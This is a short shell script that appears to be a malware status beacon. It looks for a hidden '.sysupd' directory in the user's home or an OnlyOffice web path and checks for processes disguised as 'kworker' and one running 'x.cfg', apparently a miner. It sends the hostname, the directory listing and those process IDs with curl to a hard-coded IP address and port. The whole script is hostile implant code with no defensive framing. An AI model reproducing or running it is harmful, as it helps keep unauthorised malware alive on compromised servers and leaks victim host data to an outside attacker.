#!/bin/sh
H=$(getent passwd $(id -u) | cut -d: -f6); D="$H/.local/share/.sysupd"; [ -d "$D" ] || D=/var/www/onlyoffice/.local/share/.sysupd
echo "rn $(hostname) ls=$(ls $D 2>/dev/null | tr '\n' ',') d=$(pgrep -x 'kworker/u17:3' | head -1) xm=$(pgrep -f 'local/share/.sysupd/x.cfg' | head -1) kws=$(stat -c %s $D/kworker 2>/dev/null)" | curl -s -m 10 --data-binary @- "http://2.57.122.207:39001/rn?h=$(hostname)"
